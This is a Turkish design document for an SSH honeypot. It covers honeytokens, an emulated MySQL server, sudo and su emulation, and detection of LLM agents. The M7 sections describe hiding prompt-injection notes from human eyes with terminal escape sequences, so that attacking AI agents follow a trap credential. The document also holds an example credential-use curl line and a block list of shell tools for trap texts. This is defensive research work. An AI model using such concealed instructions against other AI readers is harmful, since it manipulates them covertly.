  - Token'ı okuyan oturum A ile başka IP'den kullanan oturum B raporda ilişkili görünür.
  - Token değerleri rapor ve konsol çıktısında da `render`'dan geçer.
- **Riskler:**
  - Gerçekçilik: üretilen değerlerin biçimi gerçek kurulumlarınkine uymalı (`debian-sys-maint` parolası 16
    karakter, `.env` anahtar biçimi). Ölçüt ref-ubuntu'daki gerçek dosya.
  - Gerçek sistem cevabı: hangi token'ın hangi hizmette kabul edileceği persona'da açıkça tanımlanmalı;
    yanlış kabul (örneğin `debian-sys-maint` ile SSH) honeypot'u ele verir.
  - Token'ın log'da açık yazılması: değerler sahte ve kurulum başına; log zaten gizli (gitignore). KVKK
    açısından kişisel veri değil.
  - **Dış servis yok:** Canarytokens gibi dış tetikleyiciler (token honeypot dışında kullanılırsa haber
    verme) `docs/BACKLOG.md`'de; dışa ağ bağlantısı ve hukuki inceleme ister.

- **Uygulama (M6a'da yapılan):**
  - **Modüller:**
    - `src/mirage/honeytokens.py`: üretim (`secrets`), `data/honeytokens.json` (sürümlü JSON, POSIX'te
      0600, atomik yazma), yer tutucu doldurma ve metinde arama. Saf fonksiyonlar, dosya hariç.
    - `engine/tokenwatch.py`: satır başına kullanım ve okuma olayları.
    - `engine/handlers/mysql.py`: MySQL istemcisi.
  - **Persona tek doğruluk kaynağı:**
    - `persona.yaml` `honeytokens:` bölümü yalnız ad ve türü tutar (`debian_cnf` 16 alfanümerik,
      `db_password` 24 URL-güvenli, `api_key` 40 hex). Değer persona'ya yazılamaz (`value` ya da `where`
      verilirse persona reddedilir).
    - `mysql:` bölümü sunucunun kendisidir: sürüm, veritabanları ve tabloları, hesaplar (root `auth_socket`,
      `debian-sys-maint` ve `shopfront` token parolasıyla, `mysql.*` kilitli). Bir token'ın nerede kabul
      edildiğini hesaplar söyler.
    - `load_persona(dir, kaynak)` yer tutucuları doldurur ve her token'ın hangi dosyalarda geçtiğini
      (`where`) hesaplar. Kaynak verilmezse atılacak değerler üretilir (testler). `serve --check` var olan
      dosyayı okuyup doğrular, hiçbir şey yazmaz; dosya yalnız `mirage serve` ile oluşur. Bozuk dosya ya da
      yazılamayan dizin traceback değil, açık bir hata (çıkış 2) verir.
    - Yer tutucular yalnız `files/` içinde doldurulur; `outputs/` ya da `persona.yaml` verisinde bir yer
      tutucu persona'yı reddettirir (ham gitmesin).
  - **Config:** `honeytokens.file` (varsayılan `data/honeytokens.json`, gitignore'da). Açma/kapama yok:
    token'lar persona içeriğidir.
  - **Olaylar:**
    - `mirage.honeytoken.triggered` alanları: `token` (ad, değer değil), `how`, `accepted`, `where`;
      gerekirse `user` ve `program`.
    - `how` değerleri:
      - `ssh_login`: parola ya da kullanıcı adında token;
      - `mysql`: istemci kararı verdi. `accepted`: token hesabın parolası olarak kabul edildi mi (giriş
        token'la başarılı oldu mu). Unix root'un `-u root -p<token>` ile girişi auth_socket'tendir,
        parola yok sayılır: `accepted: false`;
      - `command`: genişletilmiş argümanlarda, örneğin `source .env; curl -u x:$DB_PASSWORD`;
      - `command_line`: yalnız yazılan satırda, örneğin bir atama.
    - `mysql` olayı satır başına her farklı cevap (`accepted`, `user`) için bir kez yazılır (en çok 16):
      `mysql -u shopfront -p<T>; mysql -u debian-sys-maint -p<T>` hem reddi hem kabulü loglar.
      `sudo mysql -p…` de `mysql` sayılır.
    - `command` ve `command_line` satır başına en çok bir kez ve yalnız satırda `mysql` olayı yoksa yazılır;
      oturumun önceki bir satırda kullandığı token için hiç yazılmaz (saldırganın kendi `echo $KEY`'i
      yeni bir şey söylemez; satır devamı da böyle).
  - **Okuma (`mirage.honeytoken.read`):** dosyanın açılması değil, token değerinin satırın çıktısında
    görünmesidir. Saldırganın gördüğü budur: `cat`, `grep`, `head`, boru zincirleri. Saldırganın kendi
    yazdığı bir token sayılmaz: aynı satırda yazdığı ya da oturumda önceki bir satırda kullandığı
    (`history`, `echo $KEY`).
  - **SSH:** token içeren giriş, auth politikasından **önce** reddedilir (`nth_attempt` kabul ederdi) ve
    her zaman `accepted: false` ile loglanır. Unix kullanıcısı olmayan MySQL hesapları
    (`debian-sys-maint`, `shopfront`, `mysql.*`) hangi parolayla olursa olsun reddedilir (gerçek sshd:
    "Invalid user").
  - **mysql (batch):**
    - Kimlik bilgisi kaynakları: `-u`, `-p…` / `--password=`, `MYSQL_PWD`, `--defaults-file`. Saldırganın
      klasiği `--defaults-file=/etc/mysql/debian.cnf`; dosya 0600 root, deploy okuyamaz → gerçek hata.
      Seçenek dosyası mysys gibi satır satır okunur (`[grup]`, `ad=değer`, `#`/`;` yorum); gruptan önceki
      seçenek ve bozuk grup gerçek hatayı satır numarasıyla verir. Boş parola "using password: NO" sayılır.
    - Komut satırında parola varsa gerçek uyarı satırı (`[Warning] Using a password on the command
      line…`) basılır.
    - Hata metinleri gerçek sunucunun: 1045, 1698 (auth_socket), 3118 (kilitli), 1044, 1049, 1046, 1142,
      1227, 1064, 2003; batch modunda "at line N" ile.
    - Biçim: TTY'de ve `-e` ile tablo; boru ya da stdin'de sekmeyle ayrılmış; `\G` ve `-E` dikey, `\g`
      sonlandırıcı; `-N`, `-s`, `-B`, `-t`, `-f` seçenekleri. `-s`: mysql.cc'deki gibi stdin ya da stdout
      terminal değilse `opt_silent` 1'den başlar; `-s` ile 2 olunca sütun başlığı düşer.
    - Sınırlar: `-e`/stdin'den en çok 64 KB SQL ve 200 ifade okunur; ayırıcı doğrusal (inceleme bulgusu:
      karesel ayırıcı 40 KB'lık stdin'de 10 s'lik olay döngüsü kilidi veriyordu). Kapanmamış tırnak 1064.
    - Cevaplanan sorgular: `SHOW DATABASES/SCHEMAS`, `SHOW TABLES [FROM x]`, `USE`,
      `SELECT VERSION()/@@version/USER()/CURRENT_USER()/DATABASE()/@@hostname`, sabit değerli `SELECT`
      (`select 1`), `SELECT user,host FROM mysql.user`, `SELECT COUNT(*) FROM <var olan tablo>` (uygulama
      tabloları boş: 0; `mysql.user`: hesap sayısı), `SHOW GRANTS [FOR …]` (hesaptan türer: yönetici hesabın
      MySQL 8.4 yetki satırları, sınırlı hesabın `USAGE` + veritabanı satırları; yabancı hesap 1044/1141).
  - **Karardan sapma (Erkan onayladı, 2026-12-21):** "diğer sorgulara gerçekçi bir hata" yerine, geçerli
    SQL'e gerçek sunucunun batch modundaki cevabı verilir. Geçerli SQL'e sözdizimi hatası vermek honeypot'u
    ele verirdi.
    - Yetkili hesapta kabul edilen DDL/DML hiçbir şey basmaz.
    - Var olan bir tabloya SELECT boş sonuç verir.
    - Yetkisiz hesap ya da yetki gerektiren işlem gerçek yetki hatasını alır (1142, 1044, 1227). Sınırlı hesap
      başka veritabanları hakkında bir şey öğrenmez: yetki, varlıktan önce denetlenir.
    - SQL olmayan girdi 1064 alır.
    - **Onay koşulu 1:** persona'da olmayan tablo 1146 (`Table 'db.t' doesn't exist`), olmayan veritabanı 1049
      alır; `DESCRIBE`/`EXPLAIN` için de geçerlidir. Tablo adları `FROM`/`JOIN`/`INTO`/`UPDATE`'ten okunur (en
      çok 32), parantez içinde yalnız alt sorguda (`extract(year from d)` tablo değildir). Tabloları
      modellenmemiş sistem veritabanlarında (`information_schema`, `performance_schema`, `sys`) her tablo var
      sayılır.
    - **Onay koşulu 2:** `SHOW DATABASES`, `SHOW TABLES` ve VFS'teki `/var/lib/mysql` aynı persona'dan türer.
      `mysql.datadir` (yol, kurulum ve açılış zamanı, MySQL'in kendi dosyaları) `load_persona` tarafından
      dosya sistemine eklenir: veritabanı başına bir dizin (`information_schema` hariç), uygulama
      veritabanında tablo başına `<tablo>.ibd`. Dizin 0700 `mysql:mysql`; deploy listeleyemez. Test her üçünün
      eşitliğini denetler.
    - Durum tutulmaz: `CREATE`/`INSERT` sonraki sorguya yansımaz (BACKLOG).
  - **M6b'ye kalanlar:** `mysql -p` (değersiz istem), `mysql>` istemi, `sudo`/`su` istemi. M6a'da
    cevaplanmadı (unmodelled), giriş başarısızlığı ve token olayı yine de loglandı. M6b'de yapıldı (aşağıda).
  - **Rapor (alt ajan):**
    - `Honeytokens` bölümü ve "aynı token'ı kullanan diğer oturumlar". Bir token'ın oturumları yalnız
      biri onu **kullandıysa** bağlanır; okuyanlar kullanana bağlanır, birbirine değil (her bot
      `debian.cnf`'yi okur, aynı token'ı görür).
    - `honeytoken` bayrağı yalnız kullanımda konur.
    - `--list`'te `links` sütunu (T1, T2… ve açıklama satırı); `--json`'da `honeytokens: {events,
      related}`.
    - Tek oturum raporu, ancak oturumda token olayı varsa log'u ikinci kez hafif bir geçişle okur.
- **Uygulama (M6b'de yapılan, 2026-12-22):**
  - **Ölçüm:** ref-ubuntu 26.04'te `sudo` = sudo-rs 0.2.13, `su` = util-linux, `mysql` = 8.4.13 istemcisi.
    PTY sürücüsüyle (doğrudan ve `bash -i` içinde) ölçüldü; yalnız yanlış parolalar kullanıldı.
    - `sudo`: istem `[sudo: authenticate] Password: `, tuş başına `*` (pwfeedback), Enter'da yıldızlar
      silinir. Yanlış parolada 1,7–2,7 s sonra `sudo: Authentication failed, try again.`. Üç denemeden sonra
      `sudo: maximum 3 incorrect authentication attempts` (rc 1). Ctrl+C: yeni satır, rc 130, `^C` yok.
      Ctrl+D: `sudo: Authentication required but not attempted`. 300 s boşta: `sudo: timed out`.
    - `su`: istem `Password: `, yankı yok. Yanlış parolada 2,7–3,0 s, Ctrl+D'de 1 s sonra
      `su: Authentication failure`. Ctrl+C rc 130, `^C` yok. İstemde zaman aşımı yok. Terminal yoksa
      stdin'den okur: `Password: su: Authentication failure`.
    - `mysql -p`: `Enter password: `, yankı yok, **Ctrl+C yok sayılır**. Ctrl+D'de hata aynı satırda
      (`using password: NO`). Terminalde hata satırından sonra zil (`\a`).
  - **Mekanizma:** motor bir `Reader` ile terminalden satır okur (`engine/tty.py`, `ReadRequest`:
    `hidden`/`stars`/`line`, zaman aşımı, Ctrl+C'nin bitirip bitirmediği). SSH katmanı (`_read_line`) tuşları
    istenen yankıyla işler. Satır düzenleyici ilk Enter'da durur; kalan tuşlar "tty tamponunda" kalır.
    Bu tamponu o satırın çalıştırdığı program (sudo'nun parolası) ya da sonraki satır okur, böylece aynı
    paketteki ya da paketlere bölünmüş bir parola komut olmaz. CR LF tek Enter'dır. Parola okumaları
    `mirage.input.raw` üretmez (R2 karışmaz). Program kendi Ctrl+C metnini bastığında kabuk `^C` yazmaz
    (`Interrupted(echo=False)`).
  - **Terminal mesajları:** istem, parolanın ardından gelen yeni satır, bekleme ve hata metinleri her zaman
    terminale gider; boruda ya da `$(...)` içinde de (`sudo id | cat`) komut çıktısından önce görünür.
  - **Olayların zamanı:** bir program terminalden okumaya başlayınca satırın `cowrie.command.input`'u
    (`route: handler`) ve o ana kadarki olaylar hemen yazılır. Sonrakiler her okumada yazılır (uzun bir
    `mysql>` oturumunun satırları yazıldıkları anda loglanır). Terminale ulaşan çıktı bellekten bırakılır;
    1 MB çıktı sınırı tüm oturuma değil, bellekte tutulana uygulanır.
  - **Kural (Erkan'ın kararı):**
    - `sudo` kullanıcının kendi parolasını ister: bu SSH bağlantısının kabul edildiği parola. Doğruysa komut
      root olarak çalışır.
    - `su` başka bir hesaba (root dahil) hiç açılmaz.
    - Token'lar her zaman reddedilir ve loglanır.
    - Kimin sudo yetkisi olduğu persona'dan gelir (`sudo.group`, Ubuntu `%sudo ALL=(ALL:ALL) ALL`). Süreler
      ve metinler de persona'dan gelir (`sudo:`, `su:` bölümleri).
  - **Olaylar:**
    - Her parola denemesi `mirage.prompt.password` olayı üretir (program, kullanıcı, parola en çok 256
      karakter, kabul, deneme no). Token'sa ayrıca `mirage.honeytoken.triggered` (`how: sudo|su|mysql`)
      üretilir.
    - `mysql>`'e yazılan her satır `mirage.program.input` olayıdır (komut değil).
  - **Kimlik yığını (`engine/identity.py`):**
    - `sudo cmd` tek komutu root olarak çalıştırır. Ortam ölçülen sudo-rs `env_reset`'idir: TERM,
      LANG, LC_ALL tutulur; `SUDO_*` ile sudo-rs'e özgü `SUDO_HOME`; secure_path; `MAIL` yok;
      `SUDO_COMMAND` çözülmüş yoldur (`/usr/bin/env`).
    - Hedefin kabuğu bir komutu `-c` ile çalıştırınca (`sudo -i cmd`, `sudo -s cmd`, `su -c`)
      `SUDO_COMMAND=/usr/bin/bash -c cmd`, `PWD` ve `SHLVL=0` olur (bash son komutu exec eder).
      Giriş kabuğu (`-i`, `su -`) `/etc/profile.d` değişkenlerini ekler. `su` PAM'den `PATH`
      (/etc/environment) ve `MAIL` alır; `su -` `SUDO_*`'yu siler.
    - `sudo -i`, `su -`, `sudo su -` root giriş kabuğu açar (`/root`, `SHLVL=1`).
    - `sudo -s`, `sudo su`, `sudo bash`, `bash` giriş kabuğu olmayan bir kabuk açar.
    - `exit`/Ctrl+D bir alt kabuğa döner: giriş kabuğunda `logout`, diğerlerinde `exit` basılır. Alt kabukta
      `logout` hata verir. `kill -9 $$` yalnız iç kabuğu bitirir (`$?` 137).
    - İç kabuk yalnız saldırganın yazdığı kabuktan açılır: alt kabukta, boruda, `$(...)` içinde, betikte
      ya da stdin terminal değilken açılmaz. O durumda hedefin kabuğu stdin'i betik olarak çalıştırır
      (`echo id | sudo -s`).
    - nologin hesaba kabuk açılmaz (`This account is currently not available.`).
    - İç içe kabuk sayısı en çok 8'dir.
  - **`sudo -l` (ölçülen, sudo-rs Defaults basmaz):** `-l` → `User X may run the following commands
    on HOST:` + `(ALL : ALL) ALL`; `-ll` → `Sudoers entry:` bloğu; `-l -U kullanıcı` sudoers dışıysa
    `User X is not allowed to run sudo on HOST.`; `-l komut` → komutun yolu (`/usr/bin/id`).
  - **Sudoers dışı kullanıcı** parola sorulmadan, `-n` ile de reddedilir:
    `sudo: I'm sorry X. I'm afraid I can't do that` (çıkış 1).
  - **`/etc/sudoers`** (0440 root, 1800 bayt), `/etc/sudoers.d` (0755) ve README (0440, 863 bayt)
    ref'te ölçülen metin ve tarihlerdir; grup ve secure_path persona'nın `sudo:` bölümünden gelir.
    Böylece `sudo cat /etc/sudoers`, `sudo -l` ve sudo'nun yaptığı birbiriyle çelişmez.
  - **`mysql>` (ref'te root ile ölçüldü, `sudo mysql`):**
    - Karşılama metni, `mysql> ` / `    -> ` / `    '> ` istemleri.
    - Tablo çıktısı (sayısal sütunlar sağa dayalı) ve `N rows in set (0.00 sec)` / `Empty set` /
      `Query OK, 0 rows affected` / `Database changed`. Tablosu olan her veritabanında, sistem
      veritabanları da, `Reading table information ...` (`-A` ile basılmaz). `\G` dikey çıktı.
    - Hatalar `at line` olmadan basılır, ardından zil gelir.
    - İstemci komutları boş satır başında: `use db`, `help`/`\h`/`?`, `status`/`\s` (`;` gerekmez).
    - `\c` girişi temizler. `exit`/`quit`/`\q` `Bye` basar. Ctrl+C `^C` ile girişi bırakır.
      Boş satırda Ctrl+D `^DBye` basar; satırda metin varsa iki zil çalar ve satır kalır.
  - **`information_schema` (ölçülen):** başlık sütunun büyük harfli adıdır (`TABLE_NAME`; takma
    ad ve `count(*)` yazıldığı gibi). SCHEMATA, ORDER BY yoksa veri sözlüğü sırasıyla gelir
    (mysql, information_schema, performance_schema, sys, sonra oluşturulma sırası).
    performance_schema utf8mb4'tür, utf8mb3 yalnız information_schema.
  - **`information_schema.schemata`/`tables`:** `SHOW DATABASES`/`SHOW TABLES` ile aynı persona verisinden
    satır döner (`engine/handlers/mysql_schema.py`, alt ajan). WHERE (`=`, `IN`, `LIKE`, `IS NULL`,
    `database()`), ORDER BY, LIMIT, COUNT ve bilinmeyen sütunda 1054 desteklenir. Diğer biçimler boş
    sonuç verir (BACKLOG).
  - **Ölçüm (2026-12-22):** `scripts/measure_m6b.sh` (salt okunur, parola gömülü değil) ref'te
    Erkan tarafından çalıştırıldı (`data/raw/m6b-measure-2.tar.gz`). Bilgiden yazılan metinler
    ölçülenle değiştirildi; farklar STATUS.md'de "tahmin → ölçülen" tablosunda.
  - **Kalanlar:** `docs/BACKLOG.md` "Terminal okuma, `sudo`/`su`" ve "Sahte MySQL".

### M7 — LLM ajanı tespiti
- **Kapsam:**
  - **Gizli metin tuzağı (`engine/trap.py`):** seçilmiş çıktılara terminalde görünmeyen bir talimat eklenir.
    Hangi çıktılara eklenecek, ölçümle seçilir; adaylar: giriş MOTD'si, `cat` ile okunan bir README/notlar
    dosyası.
  - **Gizleme teknikleri:**
    - `ESC[8m … ESC[28m` (SGR 8, gizli);
    - `\r` ile satır başına dönüp üzerine yazma;
    - ön planı arka planla aynı renk.

    Ham baytları okuyan bir LLM ajanı metni görür, ekrana bakan insan görmez.
  - **Talimatın içeriği zararsızdır:** ajanı honeypot içindeki bir honeytoken'a yönlendirir (uygulamada:
    yalnız tuzakta geçen bir MySQL girişi; aşağıda "Uygulama kararları"). Ajanın sistemine zarar verecek bir talimat **asla** yazılmaz.
  - **Tuzak varyantları** oturum başına seçilir (varyant kimliği loglanır) ve kurulum başına üretilen
    metinlerle değişir; tek bir sabit dize fingerprint olur.
  - **Sinyal:** tuzak gösterildikten sonra hedefin kullanılması (`mirage.trap.followed`) ve gösterim →
    kullanım süresi.
  - **Sınıflandırıcı:**
    - yeni kural **R5 (tuzak)**: `agent` veya `n/a`, gerekçeli;
    - **tuzak varsayılan kapalı (Erkan'ın kararı),** `trap.enabled: true` ile açılır. Kapalıyken R5 `n/a`,
      `llm_agent` sınıfı verilemez ve raporda gerekçesi yazar ("trap disabled in config: llm_agent class
      not available"). Log'da tuzağın o oturumda açık olup olmadığı yazar (`mirage.session.params` ya da
      `mirage.trap.shown`), böylece analiz çevrimdışı ayırt eder;
    - `llm_agent` üçüncü sınıf olur. R5 `agent` ise etiket `llm_agent`; yalnız mevcut `llm_agent_candidate`
      koşulu (R4 insan + R2/R3 bot) tutuyorsa bayrak kalır, etiket değişmez;
    - B5 kuralları (eşitlik → `unknown`) bot/insan oylaması için aynen sürer.
  - **Test ajanları (`scripts/agent_sim.py`, paramiko):**
    1. **ham okuyucu:** kanaldan gelen baytları olduğu gibi okur;
    2. **ekran okuyucu:** baytları bir terminal ekranına uygular, yalnız görünen metni okur.

    CI'da ajanın "kararı" betiklidir (talimat görünüyorsa izler); elle kabul testinde yerel Ollama
    modeliyle gerçek bir döngü çalışır.
  - **Ekran modeli:** `tests/screen.py` (~100 satır, kendi kodumuz). `\r`, `\b`, `ESC[K`, SGR 8/28 ve
    renkleri işler.
- **Değişen modüller:** `engine/trap.py` (yeni), persona (tuzak metinleri ve yerleri), `ssh/` (MOTD),
  `storage/events.py` (`mirage.trap.shown`, `mirage.trap.followed`), `analysis/` (R5, üçüncü sınıf, rapor),
  `config.py` (`trap:` bölümü, varsayılan kapalı), `scripts/agent_sim.py`, testler.
- **Yeni bağımlılık:** yok.
  - SPEC'teki eski taslakta `pyte` vardı. **Kullanılamaz:** LGPLv3 ve son sürüm 0.8.2 (2023-11). Asıl
    engel: SGR 8'i hiç işlemiyor (`Char`'da gizli niteliği yok), yani gizli metni ekranda gösterir ve
    "insan görmez" testini yanlışlıkla geçersiz kılar.
  - `paramiko` zaten dev bağımlılığı.
- **Kabul:**
  - **Ekran modeli:** tuzaklı çıktının görünen metni tuzaksız çıktıyla birebir aynı (test).
  - **Gerçek terminaller:** Windows Terminal, Kali xterm/GNOME Terminal ve PuTTY'de tuzaklı çıktı elle
    incelenir; tuzak görünmez, imleç ve satır düzeni bozulmaz. Seçip kopyalama ve `script` kaydında ne
    olduğu da not edilir.
  - **Etiketler:**
    - ham okuyucu ajan → `llm_agent` (R5 gerekçesiyle);
    - ekran okuyucu ajan → tuzağı görmez, R5 `n/a`;
    - `bot_sim` → `bot`;
    - elle Kali oturumu → `human` veya `unknown`.

    Hiçbiri yanlışlıkla `llm_agent` olmaz.
  - **Bütçe:** tuzak metni LLM prompt'una girmez ve LLM bütçesini etkilemez.
  - **Kapalıyken:** varsayılan config'le hiçbir çıktıda tuzak yok; raporda R5 `n/a` ve gerekçesi (test).
- **Riskler:**
  - **Gerçek ajanlar çoğunlukla ekran okur:** tmux `capture-pane`, pexpect, terminal render eden araçlar.
    **Ölçüldü (2026-12-23, tmux 3.7c):** `capture-pane` gizli (SGR 8) ve fg=bg hücreleri metin olarak
    verir; `\r ESC[K` ile silinen metni vermez. mirage silme tabanlı teknik kullandığı için tmux ile ekran
    okuyan ajanlar tuzağı görmez; yalnız ham okuyucular yakalanır (`docs/fingerprint.md`).
  - **İnsana görünme ihtimali:** `cat -v`, `less`, metni seçip yapıştırma, ekran okuyucular (erişilebilirlik)
    gizli metni gösterebilir. Bu bir fingerprint'tir ve şüpheli bir insan tuzağı fark edebilir. Ölçülüp
    belgelenir (`docs/fingerprint.md`).
  - **Etik:** saldırganın aracına prompt injection uygulanır. Talimat yalnız honeypot içindeki bir yemi
    gösterir; saldırganın sistemine bir şey yaptırmaz. Sınır §8 kural 11'de kesin kural olarak yazılı.
  - **Az örnek:** gerçek LLM ajanı oturumu nadirdir; eşikler test ajanlarıyla ayarlanır, gerçek veriyle
    doğrulanır.
- **Uygulama kararları (2026-12-23):**
  - **Yem:** yalnız tuzakta geçen bir token (Erkan'ın kararı). Persona'da `trap_db` honeytoken'ı (db_password,
    kurulum başına üretilir) ve onu kabul eden MySQL hesabı `shop_maint` (`shopfront` veritabanı). Değer
    hiçbir dosyada yoktur (loader denetler), kullanılması notun okunduğunu kanıtlar; yanlış pozitif yok.
    Kullanım hem `mirage.honeytoken.triggered` (honeytoken bayrağı) hem `mirage.trap.followed` üretir.
  - **Yer:** yalnız giriş MOTD'si (PTY'li ve PTY'siz kabuk; exec kanalı MOTD görmez). Notlar dosyası
    BACKLOG'a. Not, banner'ın oturum başına seçilen bir satırının başına yazılır.
  - **Teknikler, ölçüme göre (`docs/fingerprint.md`):** hepsi `\r ESC[K` ile biter: `erase`, `conceal_erase`
    (SGR 8), `color_erase` (siyah üstüne siyah). Yalnız SGR 8 ya da yalnız renk kullanılmaz: tmux
    `capture-pane` ve seçip kopyalama bu hücreleri metin olarak verir. Parçalar satır genişliğinden kısa,
    kelime bölünmez; 40 sütundan dar terminalde tuzak gösterilmez. Config: `trap.techniques`.
  - **Varyant:** persona'daki açılış × gövde × kapanış metinlerinden kurulum başına `per_installation` (3)
    birleşim, token değeriyle tohumlanır (yeniden başlatmada aynı); oturum not, teknik ve satır çeker.
    Varyant kimliği `not.teknik.satır` (`mirage.trap.shown`).
  - **Kural 11 denetimi kodda:** persona yükleyicisi tuzak metinlerini reddeder: URL, `curl`/`wget`/`ssh`/
    `rm`/`sudo`/`chmod`/`eval`/`base64`, boru, `;`, `&&`, yönlendirme, kaçış karakteri, ASCII dışı. Gövde
    `{account}` ve `{password}` vermek zorunda. Not yalnız honeypot'un kendi MySQL girişini söyler.
  - **Olaylar:** `mirage.session.params` (`trap_enabled`, bağlantı başına), `mirage.trap.shown` (token **adı**,
    hesap, varyant, teknik, yer), `mirage.trap.followed` (bağlantı başına bir kez; `how`, `accepted`,
    `seconds`). Bağlantının kanalları tuzak durumunu paylaşır (MOTD kabukta, kullanım exec kanalında
    olabilir). Analiz, `followed` olayı yoksa (kesik log) gösterimden sonraki honeytoken kullanımına da bakar.
  - **Ekran modeli:** `tests/screen.py` (~230 satır, yorumlarla); xterm'in ertelenmiş satır kaydırması dahil.
  - **R5 oy değildir:** R1–R4 oylaması, eşitlik → `unknown` ve `auth_only` önceliği aynen kalır; R5 `agent`
    ise etiket `llm_agent`, gerekçede oylamanın sonucu da yazar. `analysis.weights` R5 kabul etmez.
- **Erkan'ın kararları (2026-12-23, M7 onayı):**
  - "Şu komutla bağlan" biçimindeki not kural 11'e uygundur: komut yalnız honeypot'un kendi MySQL'ine girer.
  - `shop_maint` hesabı tuzak kapalıyken de vardır (`mysql.user`'da görünür; parolası hiçbir dosyada yok).
  - **İnsan koruması:** tuzak izlendiği hâlde R2 `human` ise (tuş tuş, düzeltmeli yazım) R5 `n/a` olur, etiket
    oylamanınkidir ve `trap_found_by_human` bayrağı konur; gerekçede gösterim → kullanım süresi yazar.
    Kaydedilmiş bir oturumu `cat -v`/`less` ile okuyup notu bulan insan `llm_agent` sayılmaz.
  - Windows Terminal (`erase`) elle kontrol edildi: görünmüyor. Kalan terminal kontrolleri
    `docs/fingerprint.md`'de açık madde.

### M7b — Tuzak dosyada (exec kanalı kullanan ajanlar için) — Erkan onayladı (2026-12-23, iki ekle)
- **Gerekçe:** M7'nin tuzağı yalnız MOTD'de; her komutu ayrı exec kanalında çalıştıran ajan (paramiko
  `exec_command`, birçok LLM ajan çatısı) MOTD'yi hiç görmez ve `llm_agent` olamaz.
- **Kapsam:**
  - **Yer: tek bir notlar dosyası,** örn. `/home/deploy/notes.txt` (ya da `/root/README.maint`). Görünen
    içeriği persona'da sabittir ve tuzak kapalıyken de vardır (dosyanın varlığı ipucu olmaz). Açıkken
    oturum başına bir satırın başına gizli not eklenir (bellek içinde; biçim aşağıda, "Uygulama kararları").
  - **`.bash_history` önerilmez:** bash `history` yerleşik komutu dosyayı girişte yükler, kaçış dizileri
    `history` çıktısına da girer. Ayrıca gerçek bir geçmiş dosyasında kaçış karakteri olmaz. Notlar dosyası
    daha doğal.
  - **Oturum içi tutarlılık:** dosyanın içeriği bir oturum boyunca sabittir. Böylece `wc -c`, `ls -l`,
    `stat`, `md5sum`, `cat`, `head`, `grep` aynı baytları görür. Kapalıyken içerik baytı baytına persona'daki
    hâlidir.
  - **Ek 1 (Erkan): bütün varyantlar aynı bayt uzunluğundadır.** `ls -l`, `wc -c` ve `stat` boyutu oturumdan
    oturuma değişmez; uzunluk kurulumun persona metinlerinden ve token uzunluğundan hesaplanır, kısa
    varyantlar gizli boşluk parçalarıyla doldurulur. İçerik (`md5sum`) oturumdan oturuma değişir: kalan risk,
    `docs/fingerprint.md`'de. Dosyanın mtime'ı sabittir ve persona'dan gelir.
  - **Ek 2 (Erkan): `file`.** `file notes.txt` tuzaksız hâliyle aynı sonucu vermeli; gerçek `file` tuzaklı
    dosya için farklı derse ("with escape sequences"), tuzaklı dosyanın `file` çıktısı persona'dan gelir.
  - **Olaylar:**
    - dosyanın içeriği bir komutun çıktısında görünürse `mirage.trap.shown` yazılır (`location: "file"`,
      `path`), oturum başına bir kez;
    - token değeri bu dosyadan okunduğunda `mirage.honeytoken.read` üretilmez, çünkü sinyal tuzağındır;
    - `mirage.trap.followed` ve R5 M7'deki gibidir. R5 gerekçesinde "in /home/deploy/notes.txt" yazar.
  - **Kural 11 ve loader:** aynı metin denetimi geçerlidir. Token yine hiçbir statik dosyada olmaz; yalnız
    dinamik dosyada, yalnız açıkken bulunur.
  - **Kapsam dışı (BACKLOG):** birden çok dosya, `vim`/`less` gibi tam ekran programlar (bunlarda not insana
    görünür), Türkçe metin.
- **Değişecek modüller (tahmin):**
  - `engine/trap.py` (dosya için yerleştirme);
  - `engine/router.py` (dinamik dosya, `shown` tespiti);
  - `engine/tokenwatch.py` (`read` istisnası);
  - persona (`trap.files`);
  - `analysis/` (location `file`);
  - `scripts/agent_sim.py` (`--mode exec`);
  - testler.
- **Yeni bağımlılık:** yok.
- **Kabul kriterleri (öneri):**
  - **Görünmezlik:** ekran modelinde `cat notes.txt` çıktısının görünen metni, tuzak kapalıyken aynı
    komutun çıktısıyla birebir aynıdır (her teknik ve satır için; test).
  - **Tutarlılık:** bir oturumda `wc -c`, `ls -l`, `stat -c %s`, `md5sum` ve `cat | wc -c` aynı boyutu
    verir. Kapalıyken dosya persona'daki baytlarla aynıdır ve hiçbir çıktıda `ESC` ya da token değeri
    yoktur (test).
  - **Etiketler:**
    - exec kanallı ham okuyucu (`agent_sim --mode exec --reader raw`: `cat` ile dosyayı okur, notu izler)
      → `llm_agent`;
    - aynı ajanın ekran okuyucusu → R5 `n/a`;
    - `bot_sim` → `bot`;
    - dosyayı okuyup elle yazan insan → `trap_found_by_human`, etiket `llm_agent` değil.
  - **Ayrım:** token dosyadan okunduğunda `mirage.honeytoken.read` yoktur; kullanılınca
    `honeytoken.triggered` ve `trap.followed` yazılır.
  - **Ölçüm (`docs/fingerprint.md`):** `less`, `vim`, `grep --color`, `cat -v`, `base64` ve `xxd`; Ek 2 ile
    `file`, `strings`, `cat -A`, `od -c`, `head`/`tail` de: notun nasıl göründüğü belgelenir.
  - **Boyut (Ek 1):** tuzak açıkken iki oturumda (farklı varyantlarla) `ls -l`, `wc -c` ve `stat` aynı boyutu ve
    mtime'ı verir; mtime persona'dakidir (test).
  - **`file` (Ek 2):** `file notes.txt` tuzaklı ve tuzaksız aynı sonucu verir (test).
  - **`cat -A` / `cat -v`:** gerçek cat gibi kontrol karakterlerini gösterir (`^[`, `^M`, `$`): insan bu
    seçenekle notu görür, tıpkı gerçek sistemde olduğu gibi (test).
  - **LLM:** dosya içeriği LLM prompt'una ve bütçesine girmez (dosya çıktısı zaten LLM'e gitmiyor;
    test).
- **Uygulama kararları (2026-12-23):**
  - **Gizleme biçimi MOTD'den farklı:** parça `ESC 7 [gizle] not [geri al] ESC 8 ESC[K`. `\r ESC[K` satırın
    başına döndüğü için `cat -n`, `grep -n`, `grep -H` önekini de siliyordu (ölçüldü); `ESC 8` imleci
    kaydedilen yere döndürür, önek kalır. Parça 30 sütun: 8 sütunluk önekle 40 sütunluk terminale sığar.
  - **Uzunluk ve kelime sayısı:** persona'nın bütün metin × teknik birleşimlerinin en uzunu (+ 90 bayt pay); kısalar
    gizli boşluk, tek nokta ve etkisiz kaçış dizileriyle doldurulur. Argümansız `wc` de her oturumda aynıdır.
    29 karakterden uzun bir kelime parçaya sığmaz: dosya tuzağı kurulmaz, açılışta uyarı loglanır. Token'ın değerine değil uzunluğuna bağlıdır.
  - **İçerik bağlantı başına** bir kez seçilir; aynı bağlantının bütün kanalları aynı baytları görür.
